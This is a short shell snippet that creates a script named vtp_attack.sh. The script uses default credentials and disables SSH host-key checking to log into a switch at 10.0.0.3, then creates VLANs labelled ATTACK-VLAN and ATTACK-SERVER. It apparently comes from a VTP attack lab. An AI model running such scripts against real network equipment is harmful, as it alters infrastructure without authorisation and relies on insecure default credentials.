cat > vtp_attack.sh << 'EOF'
#!/bin/bash

SWITCH="10.0.0.3"
USER="cisco"
PASS="cisco"

sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no $USER@$SWITCH << ENDSSH
enable
configure terminal

vlan 200
 name ATTACK-VLAN

vlan 210
 name ATTACK-SERVER

end

show vlan brief
show vtp status
exit
ENDSSH
EOF

chmod +x vtp_attack.sh
